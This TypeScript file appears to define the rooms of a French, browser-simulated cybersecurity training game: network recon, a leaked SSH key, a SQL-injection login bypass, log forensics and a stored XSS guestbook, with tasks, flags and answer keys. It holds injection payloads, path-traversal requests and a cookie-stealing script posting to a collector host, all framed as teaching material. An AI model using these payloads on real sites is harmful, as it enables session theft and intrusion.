export type CyberDifficulty = 'Facile' | 'Moyen' | 'Difficile';

export type CyberTaskKind = 'text' | 'flag' | 'choice';

export interface CyberTask {
  id: string;
  title: string;
  prompt: string;
  kind: CyberTaskKind;
  answers?: string[];
  options?: string[];
  answer?: number;
  placeholder?: string;
  hint?: string;
  explanation: string;
}

export interface CyberMachine {
  hostname: string;
  user: string;
  cwd: string;
  files: Record<string, string>;
  net?: { name: string; ip: string; cidr: number }[];
  ports?: { proto?: string; local: string; process: string; state?: string }[];
  processes?: string[];
  modes?: Record<string, string>;
  restricted?: string[];
}

export interface CyberSshRule {
  key: string;
  user: string;
  host: string;
  machine: string;
  banner: string;
}

export interface CyberSqliConfig {
  path: string;
  param: string;
  successOutput: string;
}

export interface CyberRoom {
  id: string;
  number: number;
  title: string;
  tagline: string;
  description: string;
  difficulty: CyberDifficulty;
  points: number;
  duration: string;
  topics: string[];
  brief: string;
  objective: string;
  entryMachine: string;
  machines: Record<string, CyberMachine>;
  nmap?: Record<string, string>;
  web?: Record<string, string>;
  sqli?: CyberSqliConfig;
  sshRules?: CyberSshRule[];
  quickCommands: string[];
  tasks: CyberTask[];
  nextRoomId?: string;
}

const OS_RELEASE = `PRETTY_NAME="Netelier Linux 24.04 LTS"
NAME="Netelier Linux"
VERSION_ID="24.04"
ID=netelier
`;

const PASSWD = `root:x:0:0:root:/root:/bin/bash
analyste:x:1000:1000:Analyste SOC:/home/analyste:/bin/bash
backup:x:1001:1001:Compte de sauvegarde:/home/backup:/bin/bash
`;

function systemFiles(hostname: string): Record<string, string> {
  return {
    '/etc/hostname': `${hostname}\n`,
    '/etc/os-release': OS_RELEASE,
    '/etc/passwd': PASSWD,
  };
}

/* -------------------------------------------------------------------------- */
/*  Salle 1 — Reconnaissance                                                  */
/* -------------------------------------------------------------------------- */

const roomRecon: CyberRoom = {
  id: 'reconnaissance',
  number: 1,
  title: 'Reconnaissance',
  tagline: 'Cartographiez le réseau avant de toucher à quoi que ce soit.',
  description:
    "Découvrez les hôtes actifs, les ports ouverts et un commentaire oublié dans une page de test.",
  difficulty: 'Facile',
  points: 100,
  duration: '20 min',
  topics: ['Nmap', 'HTTP', 'Méthode'],
  brief:
    "Vous êtes analyste SOC junior. Le périmètre autorisé est le réseau interne 10.10.0.0/24. Votre mission : découvrir combien d'hôtes répondent, identifier les services exposés sur le serveur 10.10.0.5 et lire attentivement sa page d'accueil.",
  objective:
    "Salle d'entraînement : toutes les cibles sont fictives et simulées dans votre navigateur. Aucune requête ne quitte votre machine.",
  entryMachine: 'local',
  machines: {
    local: {
      hostname: 'poste-01',
      user: 'analyste',
      cwd: '/home/analyste',
      files: {
        ...systemFiles('poste-01'),
        '/home/analyste/README.txt':
          "Salle Reconnaissance — périmètre autorisé : 10.10.0.0/24\n\nObjectif : lister les hôtes actifs, trouver le port HTTP du serveur 10.10.0.5 et lire sa page d'accueil.\nCommandes utiles : ls, cat, nmap, curl, grep, help.",
        '/home/analyste/cibles.txt':
          "10.10.0.1    passerelle du laboratoire\n10.10.0.5    serveur web interne\n10.10.0.12   poste de test",
      },
    },
  },
  nmap: {
    '10.10.0.0/24': `Starting Nmap 7.94 ( https://nmap.org ) at 2026-03-12 09:14 CET
Nmap scan report for passerelle.labo (10.10.0.1)
Host is up (0.0011s latency).
Nmap scan report for portail.labo (10.10.0.5)
Host is up (0.00084s latency).
Nmap scan report for poste-test.labo (10.10.0.12)
Host is up (0.0013s latency).
Nmap done: 256 IP addresses (3 hosts up) scanned in 2.31 seconds`,
    '10.10.0.5': `Starting Nmap 7.94 ( https://nmap.org ) at 2026-03-12 09:16 CET
Nmap scan report for portail.labo (10.10.0.5)
Host is up (0.00091s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.6 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
MAC Address: 02:54:00:AB:CD:05 (Netelier Lab)
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 7.44 seconds`,
    '10.10.0.12': `Starting Nmap 7.94 ( https://nmap.org ) at 2026-03-12 09:18 CET
Nmap scan report for poste-test.labo (10.10.0.12)
Host is up (0.0013s latency).
All 1000 scanned ports on poste-test.labo (10.10.0.12) are in ignored states.
Not shown: 1000 filtered tcp ports (no-response)
Nmap done: 1 IP address (1 host up) scanned in 2.02 seconds`,
  },
  web: {
    'http://10.10.0.5': `<!doctype html>
<html lang="fr">
<head><meta charset="utf-8"><title>Portail interne — Netelier</title></head>
<body>
  <h1>Portail interne</h1>
  <p>Bienvenue sur le serveur de test de l'agence.</p>
  <p>Version 0.9.3 — environnement de préproduction.</p>
  <!-- TODO: retirer ce commentaire de debug avant la mise en production -->
  <!-- flag: NETELIER{recon_ports_22_80} -->
</body>
</html>`,
  },
  quickCommands: ['ls', 'cat README.txt', 'nmap 10.10.0.0/24', 'nmap -sV 10.10.0.5', 'curl http://10.10.0.5', 'help'],
  tasks: [
    {
      id: 'recon-hosts',
      title: 'Hôtes actifs',
      prompt: "Combien d'hôtes répondent sur 10.10.0.0/24 d'après le scan nmap ? (chiffre)",
      kind: 'text',
      answers: ['3', 'trois'],
      placeholder: 'Ex. 1',
      hint: 'Lancez : nmap 10.10.0.0/24',
      explanation:
        "Trois machines répondent : la passerelle 10.10.0.1, le serveur 10.10.0.5 et le poste de test 10.10.0.12. La dernière ligne du scan le confirme : « 3 hosts up ».",
    },
    {
      id: 'recon-http',
      title: 'Port HTTP',
      prompt: 'Quel port HTTP est ouvert sur 10.10.0.5 ? (numéro)',
      kind: 'text',
      answers: ['80', '80/tcp', 'tcp/80'],
      placeholder: 'Ex. 443',
      hint: 'Lancez : nmap -sV 10.10.0.5',
      explanation:
        "Le port 80/tcp est ouvert et porte nginx 1.18.0. Le port 22/tcp sert à l'administration SSH : il faut aussi le surveiller, mais il n'est pas HTTP.",
    },
    {
      id: 'recon-flag',
      title: 'Flag caché',
      prompt: "Récupérez le flag laissé dans le code source de la page d'accueil.",
      kind: 'flag',
      answers: ['NETELIER{recon_ports_22_80}'],
      placeholder: 'NETELIER{...}',
      hint: 'Lancez : curl http://10.10.0.5 puis lisez aussi les commentaires HTML.',
      explanation:
        "Le commentaire HTML laissé dans la page révèle le flag. En production, les commentaires de debug ne doivent jamais atteindre le navigateur : relisez le HTML avant chaque mise en ligne.",
    },
  ],
  nextRoomId: 'cle-exposee',
};

/* -------------------------------------------------------------------------- */
/*  Salle 2 — La clé oubliée                                                  */
/* -------------------------------------------------------------------------- */

const roomKey: CyberRoom = {
  id: 'cle-exposee',
  number: 2,
  title: 'La clé oubliée',
  tagline: "Une sauvegarde d'administration traîne sur le poste.",
  description:
    "Retrouvez une clé privée laissée dans un dossier de sauvegarde, utilisez-la et proposez la bonne remédiation.",
  difficulty: 'Facile',
  points: 150,
  duration: '25 min',
  topics: ['SSH', 'Secrets', 'Remédiation'],
  brief:
    "Un ancien stagiaire a laissé son dossier de sauvegarde sur le poste d'analyse. Il contient peut-être de quoi se connecter au serveur de sauvegarde 10.10.0.8. Retrouvez la clé, comprenez comment elle a fuité, puis remédiez.",
  objective:
    "Salle d'entraînement : le serveur 10.10.0.8 et sa clé sont simulés localement. Aucune connexion réelle n'est établie.",
  entryMachine: 'local',
  machines: {
    local: {
      hostname: 'poste-02',
      user: 'analyste',
      cwd: '/home/analyste',
      files: {
        ...systemFiles('poste-02'),
        '/home/analyste/README.txt':
          "Salle La clé oubliée — Un ancien dossier de sauvegarde est resté sur ce poste.\n\nObjectif : retrouver la clé privée, identifier le compte qu'elle ouvre sur 10.10.0.8, se connecter avec, puis récupérer le flag.\nNe modifiez rien : observez d'abord.",
        '/home/analyste/notes.txt':
          "Pensez à supprimer backups/ avant de rendre le poste.\nLe serveur 10.10.0.8 accepte encore la clé de sauvegarde pour le compte backup.",
        '/home/analyste/backups/id_ed25519': `-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACDnEtelierCleDeSauvegardeNeDoitPasResterIciAAAAA=
-----END OPENSSH PRIVATE KEY-----
# cle de sauvegarde — compte backup@10.10.0.8`,
        '/home/analyste/backups/rapport.txt':
          'Sauvegarde du 12/03/2026 — serveur 10.10.0.8 — statut : OK\nDurée : 4 min 12 s\nFichiers : 128',
      },
    },
    'backup-server': {
      hostname: 'srv-backup',
      user: 'backup',
      cwd: '/home/backup',
      files: {
        ...systemFiles('srv-backup'),
        '/home/backup/flag.txt': 'NETELIER{cle_privee_exposee}\n',
        '/home/backup/README.txt':
          "Serveur de sauvegarde de l'agence.\nCette clé donne un accès administrateur : elle doit être révoquée dès qu'elle sort du coffre.",
        '/home/backup/rapports/2026-03-12.txt':
          'Sauvegarde nocturne terminée.\nAucune anomalie détectée.',
      },
    },
  },
  sshRules: [
    {
      key: 'backups/id_ed25519',
      user: 'backup',
      host: '10.10.0.8',
      machine: 'backup-server',
      banner: `Warning: Permanently added '10.10.0.8' (ED25519) to the list of known hosts.
Bienvenue sur srv-backup (Ubuntu 22.04.4 LTS)
Dernière connexion : lundi 9 mars 2026 à 21:14 depuis 10.10.0.4`,
    },
  ],
  quickCommands: ['ls', 'cat notes.txt', 'ls backups', 'cat backups/id_ed25519', 'ssh -i backups/id_ed25519 backup@10.10.0.8', 'help'],
  tasks: [
    {
      id: 'key-file',
      title: 'Fichier exposé',
      prompt: 'Dans quel fichier se trouve la clé privée ? (chemin depuis /home/analyste)',
      kind: 'text',
      answers: ['backups/id_ed25519', 'id_ed25519', '/home/analyste/backups/id_ed25519', './backups/id_ed25519'],
      placeholder: 'Ex. dossier/fichier',
      hint: 'Explorez avec ls, puis ls backups.',
      explanation:
        "La clé privée est dans backups/id_ed25519. Une clé privée ne doit jamais être stockée dans un dossier de sauvegarde accessible à un utilisateur ordinaire.",
    },
    {
      id: 'key-user',
      title: 'Compte ciblé',
      prompt: "Quel compte la clé ouvre-t-elle sur 10.10.0.8 ?",
      kind: 'text',
      answers: ['backup', 'backup@10.10.0.8'],
      placeholder: 'Nom du compte',
      hint: 'Lisez la dernière ligne de la clé et notes.txt.',
      explanation:
        'La clé et notes.txt désignent le compte backup sur 10.10.0.8. Un compte de service doit être limité à son rôle et sa clé tournée régulièrement.',
    },
    {
      id: 'key-flag',
      title: 'Accès au serveur',
      prompt: 'Connectez-vous avec la clé, puis récupérez le flag.',
      kind: 'flag',
      answers: ['NETELIER{cle_privee_exposee}'],
      placeholder: 'NETELIER{...}',
      hint: 'ssh -i backups/id_ed25519 backup@10.10.0.8, puis ls et cat flag.txt.',
      explanation:
        "La commande ssh -i backups/id_ed25519 backup@10.10.0.8 ouvre une session sur srv-backup. Un simple ls puis cat flag.txt donne le flag.",
    },
    {
      id: 'key-remediation',
      title: 'Remédiation',
      prompt: 'Quelle est la première action de remédiation ?',
      kind: 'choice',
      options: [
        'Révoquer la clé et la retirer des sauvegardes',
        'Changer le mot de passe du compte analyste',
        'Redémarrer le serveur de sauvegarde',
        'Masquer le dossier backups avec chmod 000',
      ],
      answer: 0,
      explanation:
        "Une clé privée exposée doit être révoquée (retirée des clés autorisées) puis supprimée du stockage. Restreindre les droits ne suffit pas : la clé a déjà fuité et peut avoir été copiée.",
    },
  ],
  nextRoomId: 'portail-vulnerable',
};

/* -------------------------------------------------------------------------- */
/*  Salle 3 — Le portail vulnérable                                           */
/* -------------------------------------------------------------------------- */

const roomPortal: CyberRoom = {
  id: 'portail-vulnerable',
  number: 3,
  title: 'Le portail vulnérable',
  tagline: "Testez l'authentification d'un portail de démonstration.",
  description:
    "Analysez un formulaire de connexion simulé, contournez-le avec une injection SQL et choisissez la bonne correction.",
  difficulty: 'Moyen',
  points: 200,
  duration: '30 min',
  topics: ['Web', 'Injection SQL', 'Développement sûr'],
  brief:
    "Le portail de démonstration http://10.10.0.20 utilise un formulaire de connexion artisanal. Vous êtes autorisé à le tester. Objectif : comprendre quel paramètre est injectable, contourner l'authentification sans mot de passe, puis identifier la correction durable.",
  objective:
    "Salle d'entraînement : le portail et sa base de données sont simulés. Les requêtes curl n'atteignent aucun serveur réel.",
  entryMachine: 'local',
  machines: {
    local: {
      hostname: 'poste-03',
      user: 'analyste',
      cwd: '/home/analyste',
      files: {
        ...systemFiles('poste-03'),
        '/home/analyste/README.txt':
          "Salle Le portail vulnérable — Cible autorisée : http://10.10.0.20\n\nLe portail de connexion est une copie de test.\nObjectif : observer le formulaire, puis contourner l'authentification sans connaître de mot de passe.\nCommandes utiles : curl, nmap, cat, grep, help.",
        '/home/analyste/cible.txt':
          "Portail de démonstration : http://10.10.0.20\nFormulaire : http://10.10.0.20/connexion\nMéthode : GET (paramètres dans l'URL)",
      },
    },
  },
  nmap: {
    '10.10.0.20': `Starting Nmap 7.94 ( https://nmap.org ) at 2026-03-12 10:02 CET
Nmap scan report for portail-demo.labo (10.10.0.20)
Host is up (0.0012s latency).
Not shown: 998 closed tcp ports (reset)
PORT    STATE  SERVICE VERSION
80/tcp  open   http    Apache httpd 2.4.52 (Ubuntu)
443/tcp closed https
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 5.12 seconds`,
  },
  web: {
    'http://10.10.0.20': `<!doctype html>
<html lang="fr">
<head><meta charset="utf-8"><title>Portail de démonstration</title></head>
<body>
  <h1>Portail de démonstration</h1>
  <p>Environnement de test — ne pas utiliser en production.</p>
  <p><a href="/connexion">Accéder au formulaire de connexion</a></p>
</body>
</html>`,
    'http://10.10.0.20/connexion': `<!doctype html>
<html lang="fr">
<head><meta charset="utf-8"><title>Portail — Connexion</title></head>
<body>
  <h1>Espace membre</h1>
  <form method="get" action="/connexion">
    <label>Utilisateur <input name="utilisateur" type="text"></label>
    <label>Mot de passe <input name="mot_de_passe" type="password"></label>
    <button type="submit">Se connecter</button>
  </form>
  <!-- Le développeur a oublié de vérifier la requête côté serveur -->
</body>
</html>`,
  },
  sqli: {
    path: 'http://10.10.0.20/connexion',
    param: 'utilisateur',
    successOutput: `HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8

<h1>Connexion réussie</h1>
<p>Bienvenue, administrateur !</p>
<!-- flag: NETELIER{sql_injection_contournee} -->`,
  },
  quickCommands: ['cat README.txt', 'nmap 10.10.0.20', 'curl http://10.10.0.20', 'curl http://10.10.0.20/connexion', 'help'],
  tasks: [
    {
      id: 'portal-param',
      title: 'Champ vulnérable',
      prompt: "Quel paramètre du formulaire faut-il manipuler pour contourner l'authentification ? (nom exact)",
      kind: 'text',
      answers: ['utilisateur'],
      placeholder: 'Nom du paramètre',
      hint: 'Lisez le code HTML du formulaire avec curl http://10.10.0.20/connexion.',
      explanation:
        "Le formulaire envoie utilisateur et mot_de_passe en GET vers /connexion. L'injection testée porte sur le paramètre utilisateur, utilisé directement dans la requête SQL côté serveur.",
    },
    {
      id: 'portal-flag',
      title: 'Contournement',
      prompt: "Obtenez le flag en contournant la connexion sans mot de passe valide.",
      kind: 'flag',
      answers: ['NETELIER{sql_injection_contournee}'],
      placeholder: 'NETELIER{...}',
      hint: "Essayez : curl \"http://10.10.0.20/connexion?utilisateur=admin'--&mot_de_passe=x\"",
      explanation:
        "Des charges comme admin'-- ou ' OR 1=1 -- commentent ou rendent vraie la condition SQL et ouvrent la session administrateur. En production, une requête préparée avec paramètres liés sépare le code des données et neutralise l'injection.",
    },
    {
      id: 'portal-fix',
      title: 'Correction durable',
      prompt: 'Quelle correction empêche réellement cette injection ?',
      kind: 'choice',
      options: [
        'Utiliser des requêtes préparées avec des paramètres liés',
        'Ajouter un captcha sur le formulaire',
        'Interdire la commande curl sur le réseau',
        'Chiffrer la page avec HTTPS uniquement',
      ],
      answer: 0,
      explanation:
        "Les requêtes préparées lient les valeurs séparément du texte SQL : une saisie comme admin'-- reste une simple chaîne. Le captcha gêne l'automatisation mais ne corrige pas la faille ; HTTPS protège le transport, pas la requête.",
    },
  ],
  nextRoomId: 'analyse-incident',
};

/* -------------------------------------------------------------------------- */
/*  Salle 4 — Traces dans les journaux                                        */
/* -------------------------------------------------------------------------- */

const ACCESS_LOG = `10.10.0.14 - - [12/Mar/2026:02:41:10 +0100] "GET /accueil HTTP/1.1" 200 512 "-" "Mozilla/5.0 (X11; Linux x86_64)"
10.10.0.22 - - [12/Mar/2026:03:02:44 +0100] "GET /connexion HTTP/1.1" 200 742 "-" "Mozilla/5.0 (X11; Linux x86_64)"
10.10.0.31 - - [12/Mar/2026:03:08:12 +0100] "GET /accueil HTTP/1.1" 200 512 "-" "Mozilla/5.0 (Windows NT 10.0)"
203.0.113.77 - - [12/Mar/2026:03:12:44 +0100] "GET /connexion?utilisateur=admin HTTP/1.1" 401 118 "-" "sqlmap/1.7.2#stable (https://sqlmap.org)"
203.0.113.77 - - [12/Mar/2026:03:12:46 +0100] "GET /connexion?utilisateur=admin' HTTP/1.1" 401 118 "-" "sqlmap/1.7.2#stable (https://sqlmap.org)"
203.0.113.77 - - [12/Mar/2026:03:12:49 +0100] "GET /connexion?utilisateur=admin%27%20OR%201=1-- HTTP/1.1" 401 118 "-" "sqlmap/1.7.2#stable (https://sqlmap.org)"
203.0.113.77 - - [12/Mar/2026:03:12:53 +0100] "GET /connexion?utilisateur=admin'%20ORDER%20BY%201-- HTTP/1.1" 401 118 "-" "sqlmap/1.7.2#stable (https://sqlmap.org)"
10.10.0.22 - - [12/Mar/2026:03:13:04 +0100] "GET /accueil HTTP/1.1" 200 512 "-" "Mozilla/5.0 (X11; Linux x86_64)"
203.0.113.77 - - [12/Mar/2026:03:13:21 +0100] "GET /connexion?utilisateur=admin'%20AND%201=1-- HTTP/1.1" 401 118 "-" "sqlmap/1.7.2#stable (https://sqlmap.org)"
203.0.113.77 - - [12/Mar/2026:03:13:38 +0100] "GET /connexion?utilisateur=admin'%20AND%201=2-- HTTP/1.1" 401 118 "-" "sqlmap/1.7.2#stable (https://sqlmap.org)"
203.0.113.77 - - [12/Mar/2026:03:13:51 +0100] "GET /connexion?utilisateur=admin'%20OR%20'1'='1&mot_de_passe=x HTTP/1.1" 401 118 "-" "sqlmap/1.7.2#stable (https://sqlmap.org)"
203.0.113.77 - - [12/Mar/2026:03:14:07 +0100] "GET /connexion?utilisateur=admin'--&mot_de_passe=x HTTP/1.1" 200 934 "-" "sqlmap/1.7.2#stable (https://sqlmap.org)"
203.0.113.77 - - [12/Mar/2026:03:14:12 +0100] "GET /admin HTTP/1.1" 200 615 "-" "sqlmap/1.7.2#stable (https://sqlmap.org)"
203.0.113.77 - - [12/Mar/2026:03:14:19 +0100] "GET /admin/export?fichier=../../secret/flag.txt HTTP/1.1" 200 221 "-" "sqlmap/1.7.2#stable (https://sqlmap.org)"
203.0.113.77 - - [12/Mar/2026:03:14:26 +0100] "GET /admin/export?fichier=../../etc/passwd HTTP/1.1" 404 89 "-" "sqlmap/1.7.2#stable (https://sqlmap.org)"
10.10.0.31 - - [12/Mar/2026:05:16:02 +0100] "GET /accueil HTTP/1.1" 200 512 "-" "Mozilla/5.0 (Windows NT 10.0)"
10.10.0.14 - - [12/Mar/2026:07:48:19 +0100] "GET /connexion HTTP/1.1" 200 742 "-" "Mozilla/5.0 (X11; Linux x86_64)"
10.10.0.22 - - [12/Mar/2026:08:05:37 +0100] "GET /accueil HTTP/1.1" 200 512 "-" "Mozilla/5.0 (X11; Linux x86_64)"
`;

const roomIncident: CyberRoom = {
  id: 'analyse-incident',
  number: 4,
  title: 'Traces dans les journaux',
  tagline: 'Reconstituez une intrusion à partir des journaux.',
  description:
    "Analysez un journal d'accès et les preuves collectées pour identifier l'attaquant et le fichier exfiltré.",
  difficulty: 'Moyen',
  points: 200,
  duration: '35 min',
  topics: ['SOC', 'Journaux', 'Réponse à incident'],
  brief:
    "Le portail a été compromis cette nuit. Le SOC a récupéré le journal d'accès du serveur web et un fichier exporté par l'attaquant. À vous d'identifier l'adresse IP source, l'outil utilisé, la requête qui a réussi, puis le flag exfiltré.",
  objective:
    "Salle d'entraînement : les journaux et les preuves sont fictifs et fournis localement. Utilisez grep et cat pour mener l'enquête.",
  entryMachine: 'local',
  machines: {
    local: {
      hostname: 'soc-01',
      user: 'analyste',
      cwd: '/home/analyste',
      files: {
        ...systemFiles('soc-01'),
        '/home/analyste/README.txt':
          "Salle Traces dans les journaux — Le portail a été compromis cette nuit.\n\nLe journal logs/acces.log couvre 02:41 à 08:05.\nLes preuves collectées par le SOC sont dans preuves/.\nObjectif : identifier l'attaquant, l'outil utilisé et la requête qui a réussi, puis retrouver le flag exfiltré.",
        '/home/analyste/logs/acces.log': ACCESS_LOG,
        '/home/analyste/preuves/chronologie.txt':
          "02:41–03:08  trafic normal\n03:12–03:14  rafale de requêtes vers /connexion puis /admin/export\n03:14:19     export de ../../secret/flag.txt (statut 200)\n08:30        collecte des preuves par le SOC",
        '/home/analyste/preuves/export_7f3a.txt':
          "Export collecté par le SOC le 12/03/2026 à 08:30\nRequête source : GET /admin/export?fichier=../../secret/flag.txt (statut 200)\nContenu récupéré :\nNETELIER{journaux_attaquant_203_0_113_77}\n",
      },
    },
  },
  quickCommands: ['ls', 'cat README.txt', 'ls logs', 'grep 203.0.113.77 logs/acces.log', 'grep sqlmap logs/acces.log', 'ls preuves', 'cat preuves/export_7f3a.txt', 'help'],
  tasks: [
    {
      id: 'incident-ip',
      title: 'Adresse source',
      prompt: "Quelle adresse IP est à l'origine de l'activité suspecte ?",
      kind: 'text',
      answers: ['203.0.113.77'],
      placeholder: 'Adresse IP',
      hint: 'Cherchez les requêtes vers /admin/export avec grep export logs/acces.log.',
      explanation:
        "203.0.113.77 enchaîne les requêtes vers /connexion puis /admin/export. Elle ne correspond à aucun poste interne du réseau 10.10.0.0/24.",
    },
    {
      id: 'incident-tool',
      title: 'Outil automatisé',
      prompt: 'Quel outil reconnaît-on dans le champ User-Agent ?',
      kind: 'text',
      answers: ['sqlmap', 'sqlmap/1.7.2#stable', 'sqlmap/1.7.2'],
      placeholder: 'Nom de l’outil',
      hint: 'Affichez les lignes contenant 203.0.113.77 avec grep 203.0.113.77 logs/acces.log.',
      explanation:
        "Le User-Agent sqlmap/1.7.2#stable trahit un outil d'injection SQL automatisé. Un attaquant peut falsifier cet en-tête, mais ici il ne l'a pas fait.",
    },
    {
      id: 'incident-code',
      title: 'Requête réussie',
      prompt: "Quel code HTTP montre que la requête d'export a réussi ?",
      kind: 'text',
      answers: ['200'],
      placeholder: 'Code à 3 chiffres',
      hint: 'Regardez la ligne GET /admin/export?fichier=../../secret/flag.txt.',
      explanation:
        "Le code 200 précède la taille de la réponse sur la ligne d'export : le serveur a bien renvoyé le fichier demandé. Le 404 suivant montre qu'un autre fichier n'a pas été trouvé.",
    },
    {
      id: 'incident-flag',
      title: 'Fichier exfiltré',
      prompt: "Retrouvez le fichier exporté par l'attaquant et soumettez son flag.",
      kind: 'flag',
      answers: ['NETELIER{journaux_attaquant_203_0_113_77}'],
      placeholder: 'NETELIER{...}',
      hint: 'Explorez preuves/ avec ls, puis cat preuves/export_7f3a.txt.',
      explanation:
        "Le fichier preuves/export_7f3a.txt contient le flag. Le triplet IP 203.0.113.77, code 200 et User-Agent sqlmap rattache l'export à l'attaquant.",
    },
    {
      id: 'incident-fix',
      title: 'Réponse à incident',
      prompt: 'Quelle mesure limite en priorité ce type d’incident ?',
      kind: 'choice',
      options: [
        "Corriger l'injection SQL et valider les chemins des fichiers exportés",
        "Changer l'adresse IP du serveur web",
        'Supprimer tous les journaux après incident',
        "Désactiver HTTPS",
      ],
      answer: 0,
      explanation:
        "Bloquer l'injection SQL et la traversée de répertoire ferme le point d'entrée. Les journaux servent à l'enquête : il faut les conserver, pas les supprimer.",
    },
  ],
  nextRoomId: 'livre-or-xss',
};

/* -------------------------------------------------------------------------- */
/*  Salle 5 — Le livre d'or piégé (XSS stocké)                                */
/* -------------------------------------------------------------------------- */

const roomXss: CyberRoom = {
  id: 'livre-or-xss',
  number: 5,
  title: "Le livre d'or piégé",
  tagline: "Un message laissé sur le site s'exécute chez chaque visiteur.",
  description:
    "Analysez un livre d'or de démonstration, repérez le script injecté, comprenez ce qu'il vole et choisissez la correction.",
  difficulty: 'Moyen',
  points: 200,
  duration: '25 min',
  topics: ['Web', 'XSS stocké', 'JavaScript'],
  brief:
    "Le site de l'association (http://10.10.0.30) a un livre d'or. Depuis quelques jours, des membres se plaignent d'être déconnectés dès qu'ils lisent les messages. Vous êtes autorisé à analyser le site de test. Objectif : lire la page du livre d'or, identifier le script injecté, comprendre ce qu'il exfiltre, puis proposer la bonne correction.",
  objective:
    "Salle d'entraînement : le site et ses pages sont simulés dans votre navigateur. Aucune requête réelle n'est envoyée.",
  entryMachine: 'local',
  machines: {
    local: {
      hostname: 'poste-web',
      user: 'analyste',
      cwd: '/home/analyste',
      files: {
        ...systemFiles('poste-web'),
        '/home/analyste/README.txt':
          "Salle Le livre d'or piégé — Cible autorisée : http://10.10.0.30\n\nLe livre d'or est en consultation libre sur le site de test.\nObjectif : lire la page, repérer le script laissé par un visiteur et comprendre ce qu'il fait.\nCommandes utiles : curl, nmap, grep, cat, help.",
        '/home/analyste/cible.txt':
          "Site de l'association : http://10.10.0.30\nLivre d'or : http://10.10.0.30/livre-or\nEspace administration : http://10.10.0.30/admin\nLe formulaire accepte le HTML sans le filtrer.",
      },
    },
  },
  nmap: {
    '10.10.0.30': `Starting Nmap 7.94 ( https://nmap.org ) at 2026-03-13 09:20 CET
Nmap scan report for site-asso.labo (10.10.0.30)
Host is up (0.0010s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
80/tcp open  http    nginx 1.18.0 (Ubuntu)
443/tcp closed https
Nmap done: 1 IP address (1 host up) scanned in 4.21 seconds`,
  },
  web: {
    'http://10.10.0.30': `<!doctype html>
<html lang="fr">
<head><meta charset="utf-8"><title>Association Les P'tits Clous</title></head>
<body>
  <h1>Association Les P'tits Clous</h1>
  <p>Bienvenue sur le site de test de l'association.</p>
  <ul>
    <li><a href="/livre-or">Livre d'or</a></li>
  </ul>
</body>
</html>`,
    'http://10.10.0.30/livre-or': `<!doctype html>
<html lang="fr">
<head><meta charset="utf-8"><title>Livre d'or</title></head>
<body>
  <h1>Livre d'or</h1>
  <article class="message">
    <strong>Camille</strong> : Merci pour cette belle journée !
  </article>
  <article class="message">
    <strong>Visiteur_92</strong> : <span id="msg"></span>
    <script>
      var c = document.cookie;
      fetch('http://10.10.0.99/collecte?cookie=' + encodeURIComponent(c));
      document.getElementById('msg').innerHTML = '<img src=x onerror="fetch(\'http://10.10.0.99/collecte?cookie=\'+document.cookie)">';
    </script>
  </article>
  <article class="message">
    <strong>Léo</strong> : Super randonnée !
  </article>
</body>
</html>`,
    'http://10.10.0.30/admin': `<!doctype html>
<html lang="fr">
<head><meta charset="utf-8"><title>Administration — journal des collectes</title></head>
<body>
  <h1>Journal de bord du site (démo)</h1>
  <p>Requêtes reçues sur le collecteur simulé 10.10.0.99 :</p>
  <pre>
GET /collecte?cookie=session%3Dadmin%3B%20flag%3DNETELIER%7Bxss_stocke_livre_or%7D
  </pre>
  <!-- Analyse : le script du livre d'or exécute document.cookie et envoie la session de chaque visiteur. -->
</body>
</html>`,
  },
  quickCommands: ['cat README.txt', 'nmap 10.10.0.30', 'curl http://10.10.0.30', 'curl http://10.10.0.30/livre-or', 'curl http://10.10.0.30/admin', 'help'],
  tasks: [
    {
      id: 'xss-kind',
      title: 'Type de faille',
      prompt: 'Quel type de faille permet au message de Visiteur_92 de s’exécuter dans le navigateur des autres visiteurs ?',
      kind: 'choice',
      options: [
        'Un XSS stocké',
        'Une injection SQL',
        'Un déni de service',
        'Un détournement de VLAN',
      ],
      answer: 0,
      explanation:
        "Le script est enregistré dans le livre d'or puis renvoyé à chaque visiteur : c'est un XSS stocké. Un XSS réfléchi passe par un lien piégé, sans être enregistré.",
    },
    {
      id: 'xss-data',
      title: 'Donnée volée',
      prompt: "Quelle donnée du navigateur le script lit-il avec document.cookie ?",
      kind: 'text',
      answers: ['cookie', 'cookies', 'le cookie', 'les cookies', 'session', 'cookie de session'],
      placeholder: 'Ex. mot de passe',
      hint: 'Relisez le code du script avec curl http://10.10.0.30/livre-or.',
      explanation:
        'Le script lit document.cookie et l’envoie vers 10.10.0.99. Si le cookie de session n’est pas protégé par HttpOnly, il peut suffire à détourner la session d’un visiteur.',
    },
    {
      id: 'xss-flag',
      title: 'Session interceptée',
      prompt: 'Retrouvez le flag contenu dans le cookie collecté par le script.',
      kind: 'flag',
      answers: ['NETELIER{xss_stocke_livre_or}'],
      placeholder: 'NETELIER{...}',
      hint: 'Consultez le journal du site : curl http://10.10.0.30/admin.',
      explanation:
        "Le journal de bord montre le cookie de l'administrateur avec le flag. En production, ce cookie permettrait à l'attaquant de se connecter à la place de l'administrateur.",
    },
    {
      id: 'xss-fix',
      title: 'Correction',
      prompt: 'Quelle mesure corrige vraiment ce XSS stocké ?',
      kind: 'choice',
      options: [
        "Échapper le HTML à l'affichage et ajouter le drapeau HttpOnly aux cookies de session",
        'Changer le nom de la page /livre-or',
        'Interdire aux visiteurs de laisser un message',
        'Supprimer le HTTPS',
      ],
      answer: 0,
      explanation:
        "Échapper ou nettoyer les entrées à l'affichage empêche le script de s'exécuter. HttpOnly bloque la lecture du cookie par JavaScript. Fermer le livre d'or contourne le problème au lieu de le corriger.",
    },
  ],
  nextRoomId: 'comptes-privileges',
};

/* -------------------------------------------------------------------------- */
/*  Salle 6 — Le compte oublié (privilèges Linux)                             */
/* -------------------------------------------------------------------------- */

